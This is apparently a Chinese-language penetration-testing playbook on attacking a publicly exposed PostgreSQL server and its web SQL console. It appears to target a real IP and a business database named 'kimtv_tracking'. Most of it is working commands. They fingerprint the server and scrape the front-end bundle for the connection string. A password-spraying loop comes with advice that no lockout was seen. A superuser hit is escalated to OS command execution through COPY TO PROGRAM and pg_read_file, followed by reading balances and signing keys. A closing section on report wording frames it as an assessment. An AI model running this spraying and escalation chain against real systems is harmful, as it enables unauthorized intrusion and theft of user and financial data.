# PostgreSQL 5432 公网暴露 + web-query SQL 控制台门禁可绕过（认证面）

## 0. 前置条件
- 目标主机 5432 公网可达（实测 OPEN）。
- 无需任何凭据 / 会话；本次**未取得**有效口令，结论只到"认证面暴露 + 绕过路径成立"。
- 目标同主机存在 web-query 控制台（本例 `http://<IP>:9020`），其前端明示了 DB 连接串 —— 这是"库在哪、叫什么"的最短线索。

## 1. 确认端口在线
```bash
pg_isready -h <IP> -p 5432
# 14.225.253.233:5432 - accepting connections
```
注意：某些前置设备对任意 SYN 回 SYN-ACK，`pg_isready` 也会"accepting"。**不要停在这一步**，必须看第 2 步的 PG 协议回包。

## 2. 判据：真实 PostgreSQL 且要求口令认证
```bash
PGPASSWORD=zz psql -h <IP> -p 5432 -U zz_nonexistent -d postgres -w -tAc 'select 1'
```
回显（命中）：
```
psql: error: connection to server at "<IP>", port 5432 failed:
FATAL:  password authentication failed for user "zz_nonexistent"
```
三种回显分别代表：
| 回显 | 含义 | 处置 |
|---|---|---|
| `FATAL: password authentication failed` | 真 PG、走口令认证、源 IP 已过 pg_hba | 认证面暴露成立 → 走第 3/4 步 |
| 直接进 `psql (x.y)` 提示符 | **trust 认证**，零凭据即入 | 直接按 critical 记录，先读库 |
| `FATAL: no pg_hba.conf entry for host "..."` | 源 IP 未被授权，不是口令问题 | 换出口 IP / 走同网段跳板 |
| TCP 通但拿不到 FATAL 包 / 超时后 RST | 端口假开或落到非 PG 后端 | 换端口/换目标，别浪费时间爆破 |

注意 `-w`（never prompt）+ `PGPASSWORD` 环境变量：Bash 无 stdin，不带 `-w` 会卡在口令提示符。

## 3. 从同主机 web-query 控制台定位业务库
```bash
# ① 取 bundle 名
curl -s --noproxy '*' http://<IP>:9020/ | grep -oE '/assets/[A-Za-z0-9._-]+\.js' | sort -u
# ② 下载并找连接串
curl -s --noproxy '*' http://<IP>:9020/assets/index-<HASH>.js -o b.js   # 本例 200 / 4059940B
grep -o '127\.0\.0\.1:5432' b.js
grep -o 'SQL Terminal[^"]*' b.js
```
命中回显（本例）：
```
<span style="color:#58a6ff">postgres</span><span>:</span><span>//</span>
<span>127.0.0.1:5432</span><span>/</span><span style="color:#d2a8ff">kimtv_tracking</span>
"SQL Terminal — kimtv tracking"
```
**关键坑**：新版前端用 React JSX 把连接串拆成多个 span 渲染，`grep -o 'postgres://[^"]*'` 返回空。改用 `127.0.0.1:5432`、`SQL Terminal`、`kimtv_tracking` 这类**单段字面量**去 grep；或直接 `grep -oE '.{80}(postgres|5432).{80}'` 看上下文。

含义：`127.0.0.1` 是**服务端视角**的地址（应用与 DB 同机/同 compose 网络），公网侧对应关系要用第 1/2 步实测确认 —— 本例确认同一个 5432 在公网 OPEN。

## 4. 控制台门禁是"单点门"，不是 DB 的门
```bash
curl -s -o /dev/null -w '%{http_code}\n' http://<IP>:9020/api/me          # 401
curl -s -X POST -H 'Content-Type: application/json' \
     -d '{"username":"x","password":"x"}' http://<IP>:9020/api/login -w '\n%{http_code}\n'
# invalid credentials / 401
```
控制台的 `/api/login` 只挡前端；**DB 5432 有自己独立的认证**。拿到任一 PG 角色口令（弱口令命中、字典、应用侧 .env / 源码泄露、同栈其它站点复用）＝直接绕过控制台门读库，还多出控制台未必给的能力（`COPY TO PROGRAM`、`pg_read_file`、跨库、建角色）。

反向亦然：控制台若被弱口令登入，等于拿到一个免安装客户端的 SQL Terminal（POST /api/login 拿会话 → /api/me 确认 → 控制台内执行 SQL），同样能读库。

## 5. 定向口令尝试（限速模板）
```bash
ROLES="kimtv kimtv_tracking tracking admin postgres root app readonly"
PASSES="postgres kimtv kimtv123 kimtv_tracking kimtv_tracking123 tracking tracking123 admin admin123 root toor password 123456"
for u in $ROLES; do for p in $PASSES; do
  PGPASSWORD="$p" psql -h <IP> -p 5432 -U "$u" -d postgres -w -tAc 'select 1' >/dev/null 2>&1 \
    && { echo "HIT $u:$p"; exit 0; }
  sleep 0.2
done; done
```
实测特征（可作判据参考）：约 0.29s/次；900 次（21 角色 × ~52 口令）全部 `password authentication failed`，**无账号锁定、无 IP 封禁、无连接数耗尽** —— 说明该实例未启用 `pg_hba` 级 fail2ban / 未做 per-IP 限速，可以放心做中等规模喷洒（仍建议 ≤1 req/0.2s，避免触发上游 WAF 的连接层告警）。

命中后立刻判权限（区分"能读一个库"与"整栈接管"）：
```bash
PGPASSWORD='<口令>' psql -h <IP> -p 5432 -U <角色> -d <库> -w -Atc \
 "select version(),current_user,inet_server_addr(),(select rolsuper from pg_roles where rolname=current_user);"
```
`rolsuper=t` → `COPY (SELECT 1) TO PROGRAM 'id'; SELECT pg_read_file(...)` 拿 OS 命令（完整链路见知识库 id=937）。

## 6. 失败原因对照
| 现象 | 含义 / 处理 |
|---|---|
| `pg_isready` accepting 但 psql 拿不到 FATAL | 端口假开 / 前置设备，不是 PG |
| 所有角色同形 FATAL | 口令确实不在字典里；回头找应用侧泄露（.env、compose、前端 bundle、Git 历史、同栈复用） |
| `no pg_hba.conf entry` | 本机 IP 不在白名单，换出口 IP |
| `sslmode=disable` 被拒 | 目标强制 SSL，改 `sslmode=require` |
| bundle 里 grep 不到 `postgres://` | 被 JSX/模板拆段了，按第 3 步换关键词 |
| 控制台 `/api/login` 401 但 DB 可连 | 正常：两套独立认证，DB 才是真入口 |
| `FATAL: too many connections` | 上游有连接数限制，降并发、加 sleep |

## 7. 影响边界的写法（报告口径）
- 已证实：5432 公网 OPEN、真实 PG、口令认证面可达、该库即控制台业务库。
- 未证实：无任何有效角色口令 → **不得**写成"数据库已接管/已读数据"。口径 = "认证面暴露（credential-reuse / weak-credential 可利用面）+ 控制台门禁可被 DB 直连绕过"。
- 一旦命中口令，据角色权限升级为 high/critical，并按 id=937 的取证清单读业务表（用户/余额/流水/签名密钥）。